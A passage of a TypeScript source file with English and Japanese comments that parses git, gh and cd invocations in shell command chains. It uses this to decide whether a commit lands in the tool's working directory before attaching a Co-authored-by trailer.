// repository git acts on.
//
// 日本語
// `GIT_NAMESPACE` は意図的に含めない。同一リポジトリ内で ref 名に接頭辞を付けるだけで、
// 作業ツリーとオブジェクトストアは変わらないため、その下での `git commit` も cwd のリポジトリに入る。
// この集合は「git が操作するディスク上のリポジトリを変える」変数だけを対象にする。
const GIT_ENV_SHIFTS_REPO = new Set([
  'GIT_DIR',
  'GIT_WORK_TREE',
  'GIT_COMMON_DIR',
  'GIT_INDEX_FILE',
]);

/**
 * Match the `KEY=` prefix of a `KEY=value` token and return KEY,
 * or null if the token isn't a leading env-var assignment. Centralised
 * so the leading-env-strip and the env-wrapper KEY=VALUE strip share
 * the same parsing.
 *
 * 日本語
 * `KEY=value` 形式トークンの `KEY=` 接頭辞にマッチし KEY を返す。先頭の環境変数代入でなければ null。
 * 先頭の env 代入除去と、env ラッパーの KEY=VALUE 除去が同じパース処理を共有するよう一箇所にまとめている。
 */
function leadingEnvAssignmentKey(token: string): string | null {
  const m = /^([A-Za-z_][A-Za-z0-9_]*)=/.exec(token);
  return m ? m[1]! : null;
}

/**
 * Walk a `git ...` token sequence past git's global flags
 * (`-c key=val`, `-C path`, `--no-pager`, `--git-dir`, `--work-tree`,
 * `--namespace`, etc.) to find the actual subcommand. Without this,
 * `git -c k=v commit -m x` and `git --no-pager commit -m x` would
 * silently slip past a fixed-position check at index 1.
 *
 * `changesCwd` is true when any of the consumed flags would relocate
 * the working directory (`-C`, `--git-dir`, `--work-tree`).
 *
 * 日本語
 * `git ...` のトークン列を、git のグローバルフラグ（`-c key=val`、`-C path`、`--no-pager`、
 * `--git-dir`、`--work-tree`、`--namespace` など）を越えてたどり、本当のサブコマンドを見つける。
 * これが無いと `git -c k=v commit -m x` や `git --no-pager commit -m x` が、インデックス 1 固定の
 * 判定を黙ってすり抜けてしまう。
 *
 * 消費したフラグのいずれかが作業ディレクトリを移動させる（`-C`、`--git-dir`、`--work-tree`）場合、
 * `changesCwd` は true になる。
 * 【補足】この JSDoc は直後の定数ではなく、少し下の parseGitInvocation() の説明である。
 */
// Two-token global flags whose second token is consumed as a value.
// 2 トークン構成のグローバルフラグ（2 つ目のトークンを値として消費する）。
const GIT_GLOBAL_FLAGS_TAKES_VALUE = new Set([
  '-c',
  '-C',
  '--git-dir',
  '--work-tree',
  '--namespace',
  '--exec-path',
  '--config-env',
  '--super-prefix',
  '--list-cmds',
]);
// Flags whose presence shifts cwd interpretation.
// 存在するだけで cwd の解釈を変えるフラグ。
const GIT_GLOBAL_FLAGS_SHIFTS_CWD = new Set(['-C', '--git-dir', '--work-tree']);

// `-C .` (and `./`, attached `-C.`) are no-op cwd shifts; treating
// them as cwd-changing would suppress attribution for `git -C . commit`
// (a common alias for "explicit current dir").
//
// Empty string is intentionally NOT treated as no-op even though
// `-C "" commit` is technically a no-op — `shell-quote` returns ''
// for any env-var or command-substitution that it cannot resolve at
// parse time (e.g. `-C $HOME`, `-C $REPO_ROOT`, `-C $UNSET`), so
// the literal-empty and the unknown-env-var cases are
// indistinguishable from our static view. Treating them as no-op
// would silently stamp our Co-authored-by trailer onto a commit
// that lands in whatever repo `$HOME`/`$REPO_ROOT` resolves to at
// runtime. Conservative skip is the safer call; the only missed
// attribution is for `-C $PWD commit` (rare) and literal `-C ""
// commit` (malformed and won't actually commit).
//
// Same conservatism applies to literal absolute paths that happen
// to resolve to cwd at runtime — we only have the argv at parse
// time, so the cheap textual comparison is what we can reasonably
// check here.
//
// 日本語
// `-C .`（および `./`、連結形の `-C.`）は cwd を変えない no-op である。これを cwd 変更とみなすと、
// `git -C . commit`（「明示的にカレントディレクトリ」を指すよくある書き方）の帰属付与が抑止されてしまう。
//
// 空文字列は、`-C "" commit` が厳密には no-op であるにもかかわらず、意図的に no-op 扱いしない。
// `shell-quote` はパース時に解決できない環境変数やコマンド置換（例: `-C $HOME`、`-C $REPO_ROOT`、
// `-C $UNSET`）に対して '' を返すため、静的な視点からは「リテラルの空文字」と「不明な環境変数」を
// 区別できない。no-op 扱いすると、実行時に `$HOME`/`$REPO_ROOT` が指すリポジトリのコミットに
// Co-authored-by トレーラーを黙って付けてしまう。保守的にスキップする方が安全で、取りこぼすのは
// `-C $PWD commit`（まれ）とリテラルの `-C "" commit`（不正な形で実際にはコミットされない）だけである。
//
// 実行時にたまたま cwd に解決されるリテラルの絶対パスにも同じ保守性を適用する。パース時点では
// argv しか無いので、ここで現実的に行えるのは安価な文字列比較である。
function isNoopCwdTarget(target: string): boolean {
  const t = target.trim();
  return t === '.' || t === './';
}

function parseGitInvocation(tokens: string[]): {
  subcommand: string | undefined;
  changesCwd: boolean;
} {
  let i = 1; // skip 'git' （先頭の 'git' を飛ばす）
  let changesCwd = false;
  while (i < tokens.length) {
    const t = tokens[i]!;
    if (GIT_GLOBAL_FLAGS_TAKES_VALUE.has(t)) {
      const value = tokens[i + 1] ?? '';
      // For `-C` specifically, the value is the new cwd. `-C .` is
      // a no-op so don't flip changesCwd. (`--git-dir`/`--work-tree`
      // path arguments aren't cwd in the same sense — leave those
      // unconditional.)
      //
      // 日本語
      // `-C` の場合だけ、値が新しい cwd になる。`-C .` は no-op なので changesCwd を立てない。
      // （`--git-dir`/`--work-tree` のパス引数は同じ意味での cwd ではないので、無条件に立てたままにする。）
      if (t === '-C') {
        if (!isNoopCwdTarget(value)) changesCwd = true;
      } else if (GIT_GLOBAL_FLAGS_SHIFTS_CWD.has(t)) {
        changesCwd = true;
      }
      i += 2;
      continue;
    }
    // Attached-value form: `--git-dir=path`, `--work-tree=path`, etc.
    // 値を連結した形: `--git-dir=path`、`--work-tree=path` など。
    if (t.startsWith('--git-dir=') || t.startsWith('--work-tree=')) {
      changesCwd = true;
      i++;
      continue;
    }
    // Attached-value form for `-C`: `git -C/path commit ...` and
    // `git -C. commit ...`. Git accepts both `-C path` (handled
    // above by TAKES_VALUE) and the concatenated form. shell-quote
    // tokenises the latter as a single `-Cpath` token.
    //
    // 日本語
    // `-C` の値連結形: `git -C/path commit ...` や `git -C. commit ...`。git は `-C path`（上の
    // TAKES_VALUE で処理済み）と連結形の両方を受け付け、shell-quote は後者を 1 つの `-Cpath` トークンにする。
    if (t.length > 2 && t.startsWith('-C')) {
      const value = t.slice(2);
      if (!isNoopCwdTarget(value)) changesCwd = true;
      i++;
      continue;
    }
    // Other long/short flag (no separate arg, e.g. --no-pager,
    // --version, --bare, -p).
    // その他の長い/短いフラグ（別引数を取らないもの。例: --no-pager、--version、--bare、-p）。
    if (t.startsWith('-')) {
      i++;
      continue;
    }
    // First non-flag is the subcommand.
    // フラグでない最初のトークンがサブコマンド。
    return { subcommand: t, changesCwd };
  }
  return { subcommand: undefined, changesCwd };
}

/**
 * Leading tokens the loose commit recogniser skips over: shell
 * control-flow keywords and noise words that `splitCommands` leaves at
 * the front of a segment because it splits on operators only and has
 * no shell-grammar notion — `if true; then git commit` yields the
 * segment `then git commit`, `while …; do git commit; done` yields
 * `do git commit`, and `time git commit` / `! git commit` never get
 * split at all. The amend guard recognises every one of these
 * spellings, so registration must recognise them too (#12514).
 *
 * 日本語
 * 緩いコミット認識処理が読み飛ばす先頭トークン: シェルの制御構文キーワードとノイズ語。
 * `splitCommands` は演算子でしか分割せずシェル文法を理解しないため、これらがセグメント先頭に残る。
 * 例: `if true; then git commit` は `then git commit` というセグメントになり、
 * `while …; do git commit; done` は `do git commit` になる。`time git commit` / `! git commit` は
 * そもそも分割されない。amend ガードはこれらすべての書き方を認識するので、コミット登録側も
 * 認識しなければならない（#12514）。
 */
const COMMIT_RECOGNITION_LEADING_NOISE: ReadonlySet<string> = new Set([
  'if',
  'then',
  'else',
  'elif',
  'fi',
  'while',
  'until',
  'for',
  'do',
  'done',
  'time',
  '!',
  '{',
  '}',
]);

/**
 * The program recogniser shared by `gitCommitContext`,
 * `findAttributableCommitSegment` and `isAmendCommit` (#12514): skip leading
 * control-flow/noise keywords and match the program on its
 * basename (see `programBasename`), so `then git commit`,
 * `time git commit`, `! git commit` and `/usr/bin/git commit` all
 * resolve to the `git` invocation a `tokens[0] === 'git'` check
 * misses. Returns the token slice starting at the recognised program,
 * or `null` when the segment is nothing but noise. The slice keeps the
 * program token at index 0 so `parseGitInvocation` applies unchanged.
 *
 * 日本語
 * `gitCommitContext`、`findAttributableCommitSegment`、`isAmendCommit` が共有するプログラム認識処理
 * （#12514）。先頭の制御構文/ノイズキーワードを読み飛ばし、プログラムを basename で照合する
 * （`programBasename` 参照）。これにより `then git commit`、`time git commit`、`! git commit`、
 * `/usr/bin/git commit` がすべて `git` の呼び出しに解決される（`tokens[0] === 'git'` 判定では見落とす）。
 * 認識したプログラムから始まるトークン列を返し、セグメントがノイズだけなら `null` を返す。
 * プログラムのトークンをインデックス 0 に残すので、`parseGitInvocation` をそのまま適用できる。
 */
function skipCommitRecognitionNoise(tokens: string[]): string[] | null {
  let i = 0;
  while (
    i < tokens.length &&
    COMMIT_RECOGNITION_LEADING_NOISE.has(tokens[i]!)
  ) {
    i++;
  }
  if (i >= tokens.length) return null;
  return tokens.slice(i);
}

/**
 * Basename a program token and drop a Windows `.exe` suffix.
 *
 * `getCommandRoot` stops at the basename and keeps the suffix (pinned
 * as `bar.exe` by `utils/shell-utils.test.ts`), so this deliberately
 * goes one step further: recognition here is purely textual —
 * `shell.ts` has no `process.platform` branch — and
 * `"C:\Program Files\Git\cmd\git.exe" commit` is the spelling a
 * Windows session really produces. Without the strip neither `git`
 * branch fires, the commit lands unregistered, and the follow-up bare
 * `git commit --amend` is hard-blocked with the false reason #12514
 * set out to remove. Same normalisation the guard side already
 * applies (`dangerousRules.stripWindowsExecutableSuffix`).
 *
 * 日本語
 * プログラムのトークンを basename にし、Windows の `.exe` 拡張子を落とす。
 *
 * `getCommandRoot` は basename で止まり拡張子を残す（`utils/shell-utils.test.ts` が `bar.exe` で固定）ので、
 * ここでは意図的にもう一歩進める。この認識は純粋に文字列ベースで（`shell.ts` に `process.platform` の
 * 分岐は無い）、`"C:\Program Files\Git\cmd\git.exe" commit` は Windows セッションが実際に生成する書き方である。
 * 拡張子を落とさないとどちらの `git` 分岐も発火せず、コミットが未登録のままになり、続く素の
 * `git commit --amend` が、#12514 が取り除こうとした誤った理由でハードブロックされてしまう。
 * ガード側がすでに適用している正規化（`dangerousRules.stripWindowsExecutableSuffix`）と同じ処理。
 */
function programBasename(program: string): string {
  const base = program.split(/[\\/]/).pop()!;
  return base.endsWith('.exe') ? base.slice(0, -'.exe'.length) : base;
}

/**
 * Classify whether a command chain (potentially compound) contains a
 * `git commit` invocation, and whether that invocation lands in the
 * tool's initial cwd.
 *
 * Two flags are returned because the answers feed different decisions:
 * - `hasCommit` is the broader "did the user try to commit anywhere
 *   in this chain?" — used to refuse background mode.
 * - `attributableInCwd` is the stricter "is it safe to capture HEAD
 *   in our cwd and write a note to that repo?" — used by the actual
 *   trailer rewrite, the git-notes write, and session-commit
 *   registration (`trackSessionCommit`).
 *
 * Program recognition is loose (#12514): leading control-flow/noise
 * keywords are skipped and the program is matched on its basename (see
 * `skipCommitRecognitionNoise`), so `if …; then git commit; fi`,
 * `time git commit`, `! git commit` and `/usr/bin/git commit` all
 * resolve to the `git` invocation they execute. The amend guard
 * recognises those spellings, so every gate fed by this walk must too
 * — a commit the guard would block must be a commit that can register.
 *
 * Walks segments in order so a `cd` AFTER an in-cwd commit doesn't
 * invalidate that commit's attribution; only a `cd` (or `git -C` /
 * `--git-dir` / `--work-tree`) BEFORE the commit shifts safety. The
 * loose recognition also covers a `cd` hidden behind a noise keyword
 * (`if …; then cd /elsewhere; fi; git commit`), which a
 * `tokens[0]`-only walk would miss.
 *
 * `cwdShifted` is intentionally a one-way latch — it isn't reset on
 * a subsequent `cd .` or `cd ..`, so harmless cd cycles like
 * `cd src && cd .. && git commit -m x` will conservatively skip
 * attribution. The trade-off matches the wrong-repo guard's intent
 * (better miss than corrupt unrelated repos).
 *
 * 日本語
 * コマンドチェーン（複合コマンドもありうる）に `git commit` 呼び出しが含まれるか、そしてその呼び出しが
 * ツールの初期 cwd 内で行われるかを分類する。
 *
 * 2 つのフラグを返すのは、それぞれが別の判断に使われるため:
 * - `hasCommit` は広い意味の「このチェーンのどこかでコミットしようとしたか」。バックグラウンド実行の
 *   拒否に使う。
 * - `attributableInCwd` は厳しい意味の「cwd で HEAD を取得し、そのリポジトリに note を書いて安全か」。
 *   実際のトレーラー書き換え、git notes の書き込み、セッションコミット登録（`trackSessionCommit`）に使う。
 *
 * プログラム認識は緩い（#12514）。先頭の制御構文/ノイズキーワードを読み飛ばし、プログラムを basename で
 * 照合する（`skipCommitRecognitionNoise` 参照）。これにより `if …; then git commit; fi`、
 * `time git commit`、`! git commit`、`/usr/bin/git commit` は、実際に実行される `git` 呼び出しに解決される。
 * amend ガードはこれらの書き方を認識するので、この走査に依存するすべてのゲートも認識しなければならない
 * — ガードがブロックするコミットは、登録できるコミットでなければならない。
 *
 * セグメントを順に走査するので、cwd 内のコミットの「後」にある `cd` はそのコミットの帰属を無効にしない。
 * 安全性を変えるのはコミットの「前」の `cd`（または `git -C` / `--git-dir` / `--work-tree`）だけである。
 * 緩い認識は、ノイズキーワードの後ろに隠れた `cd`（`if …; then cd /elsewhere; fi; git commit`）も
 * 拾う。`tokens[0]` だけを見る走査では見落とすケースである。
 *
 * `cwdShifted` は意図的に一方向のラッチ（一度立つと戻らない）である。後続の `cd .` や `cd ..` でも
 * リセットされないので、`cd src && cd .. && git commit -m x` のような無害な往復でも保守的に帰属付与を
 * スキップする。このトレードオフは誤リポジトリガードの意図（無関係なリポジトリを壊すより取りこぼす方がよい）に合う。
 */
function gitCommitContext(
  command: string,
  cwd: string,
): {
  hasCommit: boolean;
  attributableInCwd: boolean;
} {
  let hasCommit = false;
  let attributable = false;
  let cwdShifted = false;

  for (const sub of splitCommands(command)) {
    const rawTokens = tokeniseSegment(sub);
    if (!rawTokens || rawTokens.length === 0) continue;

    const tokens = skipCommitRecognitionNoise(rawTokens);
    if (!tokens) continue;
    const program = programBasename(tokens[0]!);

    if (program === 'cd' || program === 'pushd') {
      // A cd / pushd before any commit might redirect a later
      // `git commit` into a different repo. A cd AFTER the commit
      // doesn't matter for the commit we already saw.
      //
      // A heuristic relaxation: cd targets that keep us inside this
      // repository — a relative path without upward escape, or an
      // absolute path under the shell's cwd — almost always stay in the
      // same repo. The very common `cd subdir && git commit -m "..."`
      // and `cd /abs/repo && git commit -m "..."` flows are the
      // motivating cases — same repo, same toplevel, attribution is
      // still safe. Only
      // mark as shifted when the target *could* land us in a different
      // repo. We can't be 100% certain without running `git rev-parse
      // --show-toplevel` after the cd, which would require a synchronous
      // fs/exec call that the rest of this walk avoids — the heuristic
      // covers the common case and stays conservative on the rest.
      //
      // 日本語
      // コミットより前の cd / pushd は、後続の `git commit` を別リポジトリへ向ける可能性がある。
      // すでに見たコミットより後の cd は関係ない。
      //
      // ヒューリスティックな緩和: このリポジトリ内に留まる cd 先（上方向へ抜けない相対パス、または
      // シェルの cwd 配下の絶対パス）は、ほぼ常に同じリポジトリに留まる。非常によくある
      // `cd subdir && git commit -m "..."` や `cd /abs/repo && git commit -m "..."` が動機となったケースで、
      // 同じリポジトリ・同じトップレベルなので帰属付与は安全である。行き先が別リポジトリに
      // なり「得る」場合だけ shifted を立てる。100% 確実にするには cd 後に `git rev-parse --show-toplevel`
      // を実行する必要があるが、それにはこの走査が避けている同期的な fs/exec 呼び出しが必要になる。
      // ヒューリスティックはよくあるケースをカバーし、それ以外では保守的に振る舞う。
      if (!hasCommit && cdTargetMayChangeRepo(tokens, cwd)) cwdShifted = true;
      continue;
    }
    if (program === 'popd') {
      // `popd` returns to a previous directory in the bash dir-stack.
      // Without tracking the stack we can't know whether the resulting
      // cwd is the same repo or a different one — treat conservatively
      // as a shift before any commit.
      //
      // 日本語
      // `popd` は bash のディレクトリスタック上の以前のディレクトリへ戻る。スタックを追跡しないと、
      // 戻った先が同じリポジトリか別リポジトリか分からないので、コミット前なら保守的に移動扱いにする。
      if (!hasCommit) cwdShifted = true;
      continue;
    }

    if (program === 'git') {
      const { subcommand, changesCwd } = parseGitInvocation(tokens);
      if (subcommand === 'commit') {
        hasCommit = true;
        // The commit lands in our cwd only if no preceding cd shifted
        // us and this very invocation didn't redirect via -C/--git-dir.
        // コミットが cwd に入るのは、前の cd で移動しておらず、かつこの呼び出し自身も
        // -C/--git-dir で向け先を変えていない場合だけ。
        if (!cwdShifted && !changesCwd) attributable = true;
      } else if (changesCwd && !hasCommit) {
        // `git -C /path status` and friends signal cwd-elsewhere
        // intent; subsequent in-cwd commits in this chain are unusual
        // enough to be conservative about.
        //
        // 日本語
        // `git -C /path status` などは「cwd 以外で作業する」意図を示す。同じチェーンでその後に
        // cwd 内でコミットするのは珍しいので、保守的に扱う。
        cwdShifted = true;
      }
    }
  }

  return { hasCommit, attributableInCwd: attributable };
}

/**
 * Walk a `gh ...` token sequence past gh's global flags
 * (`--repo owner/repo`, `--hostname host`, `--help`, `--version`) and
 * return the resulting subcommand chain. Same purpose as
 * `parseGitInvocation`: a fixed-position check at index 1 misses
 * `gh --repo owner/repo pr create ...`, which is a common form.
 *
 * 日本語
 * `gh ...` のトークン列を gh のグローバルフラグ（`--repo owner/repo`、`--hostname host`、`--help`、
 * `--version`）を越えてたどり、残りのサブコマンド列を返す。`parseGitInvocation` と同じ目的で、
 * インデックス 1 固定の判定だと、よく使われる `gh --repo owner/repo pr create ...` を見落とす。
 * 【補足】この JSDoc は直後の定数ではなく parseGhInvocation() の説明。
 */
const GH_GLOBAL_FLAGS_TAKES_VALUE = new Set(['--repo', '-R', '--hostname']);

function parseGhInvocation(tokens: string[]): string[] {
  let i = 1; // skip 'gh' （先頭の 'gh' を飛ばす）
  while (i < tokens.length) {
    const t = tokens[i]!;
    if (GH_GLOBAL_FLAGS_TAKES_VALUE.has(t)) {
      i += 2;
      continue;
    }
    if (
      t.startsWith('--repo=') ||
      t.startsWith('--hostname=') ||
      t.startsWith('-R=')
    ) {
      i++;
      continue;
    }
    if (t.startsWith('-')) {
      i++;
      continue;
    }
    return tokens.slice(i);
  }
  return [];
}

/**
 * Heuristic: does this `cd` invocation potentially redirect us into
 * a different repository? Used by `gitCommitContext` to decide
 * whether a subsequent `git commit` in the same chain is still
 * attributable in our cwd.
 *
 * Returns true (conservative — assume shift) when the target escapes
 * upward (`..`), goes to `$HOME` / `~`, contains an env-var (we can't
 * resolve it statically), or is missing entirely (`cd` alone goes to
 * `$HOME`). Plain relative paths like `cd src`, `cd ./packages/foo`,
 * or `cd subdir/nested` are treated as in-repo.
 *
 * An absolute target is resolved against `cwd` (the directory the shell
 * command runs in, #12514-A): landing on that directory or in a
 * subdirectory of it cannot change the repository, so the very common
 * `cd /abs/path/to/this/repo && git commit -m "..."` spelling keeps
 * attribution. Anything else absolute — a sibling, an unrelated tree —
 * still shifts. Resolution is static (`path.resolve`) on purpose: the
 * walk must not spawn `git rev-parse` (see `gitCommitContext`). Because
 * it never touches the filesystem, a symlink or a nested repo inside
 * `cwd` is a known residue of this heuristic, and containment is
 * measured against `cwd`, not the repository root.
 *
 * 日本語
 * ヒューリスティック: この `cd` 呼び出しが別リポジトリへ移動させる可能性があるか。`gitCommitContext` が、
 * 同じチェーン内の後続 `git commit` がまだ cwd で帰属付与可能かを判断するのに使う。
 *
 * 行き先が上方向へ抜ける（`..`）、`$HOME` / `~` へ行く、環境変数を含む（静的に解決できない）、
 * または行き先が無い（`cd` 単体は `$HOME` へ行く）場合は true（保守的に「移動あり」とみなす）を返す。
 * `cd src`、`cd ./packages/foo`、`cd subdir/nested` のような素の相対パスはリポジトリ内とみなす。
 *
 * 絶対パスの行き先は `cwd`（シェルコマンドが実行されるディレクトリ、#12514-A）を基準に解決する。
 * そのディレクトリ自身かサブディレクトリに着地するならリポジトリは変わらないので、非常によくある
 * `cd /abs/path/to/this/repo && git commit -m "..."` という書き方でも帰属付与を維持する。それ以外の
 * 絶対パス（兄弟ディレクトリや無関係なツリー）は移動扱い。解決は意図的に静的（`path.resolve`）で、
 * 走査中に `git rev-parse` を起動してはならない（`gitCommitContext` 参照）。ファイルシステムに一切
 * 触れないため、`cwd` 内のシンボリックリンクや入れ子のリポジトリはこのヒューリスティックの既知の
 * 取りこぼしであり、包含判定はリポジトリのルートではなく `cwd` を基準にしている。
 */
function cdTargetMayChangeRepo(tokens: string[], cwd: string): boolean {
  // tokens[0] is 'cd'. The next non-flag token is the target.
  // tokens[0] は 'cd'。次のフラグでないトークンが行き先。
  let i = 1;
  while (i < tokens.length && tokens[i]!.startsWith('-')) i++;
  const target = tokens[i];
  // `cd` with no argument goes to $HOME.
  // 引数なしの `cd` は $HOME へ移動する。
  if (target === undefined) return true;
  // An env-var (`$PKG`, `${PKG}`) or a backtick substitution expands at
  // runtime, so the literal text looking contained proves nothing: with
  // `PKG=../other-repo`, `cd /repo/$PKG` resolves lexically to a path
  // under `cwd` while bash lands elsewhere. Checked before the absolute
  // branch so `/repo/$PKG` cannot be certified.
  //
  // 日本語
  // 環境変数（`$PKG`、`${PKG}`）やバッククォートによる置換は実行時に展開されるので、文字列上
  // 包含されて見えても何の証明にもならない。`PKG=../other-repo` なら、`cd /repo/$PKG` は字句上は
  // `cwd` 配下のパスに解決されるが、bash は別の場所に着地する。`/repo/$PKG` を誤って安全と
  // 認定しないよう、絶対パス分岐より前に判定する。
  if (target.includes('$') || target.includes('`')) return true;
  if (target.startsWith('/')) {
    // Same directory, or a subdirectory of it: still this repo. The
    // `path.sep` in the prefix test is load-bearing — `<repo>-sibling`
    // shares the string prefix but is a different repository.
    //
    // 日本語
    // 同じディレクトリかそのサブディレクトリなら、依然としてこのリポジトリ。前方一致判定の `path.sep` は
    // 重要で、`<repo>-sibling` は文字列としては接頭辞を共有するが別のリポジトリである。
    const root = path.resolve(cwd);
    const resolved = path.resolve(cwd, target);
    return !(resolved === root || resolved.startsWith(root + path.sep));
  }
  if (target.startsWith('~')) return true;
  // `..`, `../..`, `..\\foo` etc. could escape the repo root.
  // `..`、`../..`、`..\\foo` などはリポジトリのルートから抜け出す可能性がある。
  if (target === '..') return true;
  if (target.startsWith('../') || target.startsWith('..\\')) return true;
  // Embedded parent-dir traversal can also escape: `foo/../../escape`,
  // `./..`, `nested/..`, etc. Catching `/..` and `\..` anywhere in
  // the path covers both POSIX and Windows separators without
  // false-positiving on legitimate names that happen to contain `..`
  // (which only escape when followed by a separator).
  //
  // 日本語
  // 途中に埋め込まれた親ディレクトリ参照でも抜け出せる: `foo/../../escape`、`./..`、`nested/..` など。
  // パス中のどこかにある `/..` と `\..` を検出すれば POSIX と Windows の区切り文字の両方をカバーでき、
  // `..` をたまたま含む正当な名前（区切り文字が続く場合だけ抜け出す）を誤検出しない。
  if (target.includes('/..') || target.includes('\\..')) return true;
  // `-` is bash's "previous directory" — could be anywhere.
  // `-` は bash の「直前のディレクトリ」で、どこでもありうる。
  if (target === '-') return true;
  return false;
}

// 【補足】tree-sitter（web-tree-sitter）で bash をパースした構文木のノード型の別名。
// 以降の gh pr create 用ディレクトリ解決ロジックはこの AST を走査する。
type ShellSyntaxNode = Parser.SyntaxNode;

/**
 * The directory `gh pr create` attribution runs in. `launch` keeps the
 * tool's launch directory (the `directory` param, else the target dir);
 * `resolved` is a directory the command's own `cd` chain proved statically;
 * `opaque` means the command changes directory in a way that cannot be
 * proven without running it, so attribution falls back to `launch` and the
 * tool result says so instead of missing silently.
 *
 * 日本語
 * `gh pr create` の帰属処理を行うディレクトリ。`launch` はツールの起動ディレクトリ（`directory`
 * パラメータ、無ければ対象ディレクトリ）を維持する。`resolved` はコマンド自身の `cd` 連鎖から静的に
 * 証明できたディレクトリ。`opaque` は実行しないと証明できない形でディレクトリを変えることを意味し、
 * その場合は帰属処理が `launch` にフォールバックし、黙って取りこぼす代わりにツール結果でその旨を伝える。
 */
type GhPrCreateDirectory =
  | { kind: 'launch' }
  | { kind: 'resolved'; directory: string; repository?: string }
  | { kind: 'opaque' };

/**
 * Programs that move the shell's directory. `cd`/`pushd` name a target the
 * walk can try to prove; `popd` rotates a stack it does not model; and
 * `eval`/`source`/`.` run arbitrary code in the CURRENT shell, so they can
 * move it without naming a target anywhere in the command text. Executing a
 * script (`./move.sh`) is deliberately absent — that runs in a child and
 * cannot move us.
 *
 * 日本語
 * シェルのディレクトリを移動させるプログラム。`cd`/`pushd` は走査で証明を試みられる行き先を指定する。
 * `popd` はモデル化していないスタックを回転させる。`eval`/`source`/`.` は「現在の」シェルで任意の
 * コードを実行するため、コマンド文字列のどこにも行き先を書かずに移動しうる。スクリプトの実行
 * （`./move.sh`）は意図的に含めない — 子プロセスで動くので我々のシェルは移動しない。
 */
const DIRECTORY_CHANGING_COMMANDS = new Set([
  'cd',
  'pushd',
  'popd',
  'eval',
  'source',
  '.',
]);

/**
 * The literal program a command node invokes, or undefined when the name cannot
 * be statically decoded. Every word encoding Bash accepts for the same builtin
 * (`"cd"`, `'cd'`, `$'cd'`, `c"d"`) must decode to the literal; an undecodable
 * name (an expansion or an escape we cannot evaluate) is unprovable, and the
 * caller fails closed instead of silently dropping the move.
 *
 * 日本語
 * コマンドノードが呼び出すリテラルのプログラム名。名前を静的にデコードできなければ undefined。
 * 同じビルトインに対して Bash が受け付けるあらゆる単語表現（`"cd"`、`'cd'`、`$'cd'`、`c"d"`）は
 * リテラルにデコードされなければならない。デコードできない名前（評価できない展開やエスケープ）は
 * 証明不能であり、呼び出し側はディレクトリ移動を黙って無視するのではなく、安全側に倒す（fail closed）。
 */
function commandNodeProgramName(node: ShellSyntaxNode): string | undefined {
  const nameNode = node.childForFieldName('name');
  if (!nameNode) return undefined;
  // The `name` field is a command_name wrapper around the value node
  // (word / string / raw_string / ansi_c_string / concatenation).
  // `name` フィールドは値ノード（word / string / raw_string / ansi_c_string / concatenation）を
  // 包む command_name ラッパーである。
  const valueNode = nameNode.namedChildren[0] ?? nameNode;
  return literalShellValue(valueNode);
}

/** The program a command node invokes, basename'd like the textual walks. （コマンドノードが呼び出すプログラム名。文字列ベースの走査と同様に basename 化したもの） */
function commandNodeProgram(node: ShellSyntaxNode): string | undefined {
  const name = commandNodeProgramName(node);
  return name === undefined ? undefined : programBasename(name);
}

/**
 * Whether a command invokes a directory-changing BUILTIN. A path-qualified
 * program named `cd`/`pushd`/… (e.g. `/usr/bin/cd`, `./cd`) is an external
 * executable that runs in a child process and cannot move this shell, so it
 * must not be granted builtin cwd-changing semantics.
 *
 * 日本語
 * コマンドがディレクトリを変える「ビルトイン」を呼び出すかどうか。パス付きで `cd`/`pushd`/… という名前の
 * プログラム（例: `/usr/bin/cd`、`./cd`）は子プロセスで動く外部実行ファイルでこのシェルを移動させられない
 * ため、ビルトインとしての cwd 変更の意味を与えてはならない。
 */
function commandIsBuiltinDirectoryChanger(node: ShellSyntaxNode): boolean {
  if (node.type !== 'command') return false;
  const name = commandNodeProgramName(node);
  return (
    name !== undefined &&
    !/[/\\]/.test(name) &&
    DIRECTORY_CHANGING_COMMANDS.has(programBasename(name))
  );
}

/**
 * Whether a command creates a git worktree (`git worktree add …`). The
 * snapshot precedes spawn, so a worktree created by this very command does not
 * exist yet and a later `cd` into it would snapshot the wrong branch. Decodes
 * quoted subcommands so `git "worktree" add` / `git worktree 'add'` match too.
 *
 * 日本語
 * コマンドが git worktree を作成するか（`git worktree add …`）。スナップショットはプロセス起動前に
 * 取るので、このコマンド自身が作る worktree はまだ存在せず、その後の `cd` で移動した先は誤った
 * ブランチをスナップショットしてしまう。クォートされたサブコマンドもデコードするので、
 * `git "worktree" add` / `git worktree 'add'` も一致する。
 */
function commandCreatesWorktree(node: ShellSyntaxNode): boolean {
  if (node.type !== 'command' || commandNodeProgram(node) !== 'git') {
    return false;
  }
  const words = node.namedChildren
    .filter(
      (c) => c.type !== 'command_name' && c.type !== 'variable_assignment',
    )
    .map((c) => literalShellValue(c) ?? c.text);
  return words.some((word, i) => word === 'worktree' && words[i + 1] === 'add');
}

/**
 * Whether a subtree creates a git worktree anywhere, including inside command
 * substitutions. A worktree's filesystem effect survives the child shell, so it
 * matters even when the surrounding cd does not. A child-only cd (no worktree)
 * is deliberately NOT flagged here.
 *
 * 日本語
 * サブツリーのどこか（コマンド置換の内側も含む）で git worktree を作成するかどうか。worktree の
 * ファイルシステムへの影響は子シェルが終わっても残るので、周囲の cd が関係なくても重要である。
 * 子シェル内だけの cd（worktree 無し）は意図的にここでは検出しない。
 */
function subtreeCreatesWorktree(node: ShellSyntaxNode): boolean {
  const stack: ShellSyntaxNode[] = [node];
  while (stack.length > 0) {
    const current = stack.pop()!;
    if (commandCreatesWorktree(current)) return true;
    stack.push(...current.namedChildren);
  }
  return false;
}

/**
 * The names transitively invoked from EXECUTABLE call sites in a subtree. A
 * call inside a function body is an executable call site only when that
 * function is itself invoked, so uncalled functions cannot activate each
 * other's effects: a call recorded inside a dormant body does not count. Calls
 * outside any function body seed the closure, which then expands through the
 * bodies of the functions it reaches.
 *
 * 日本語
 * サブツリー内の「実行される」呼び出し箇所から推移的に呼ばれる名前の集合。関数本体の中の呼び出しが
 * 実行される呼び出し箇所となるのは、その関数自体が呼ばれる場合だけなので、呼ばれない関数同士が
 * 互いの効果を有効化することはない（休眠中の本体内で記録された呼び出しは数えない）。関数本体の外の
 * 呼び出しを起点（seed）とし、そこから到達する関数の本体を通じて閉包を広げる。
 * 【補足】手順: (1) スタックで AST を走査し「どの関数（'' はトップレベル）が何を呼ぶか」を callsBy に記録、
 * (2) トップレベルの呼び出しを作業リストに入れ、callsBy を推移的にたどって invoked を求める。
 */
function invokedFunctionNames(node: ShellSyntaxNode): Set<string> {
  // enclosing '' is the subtree's top level; a function name otherwise.
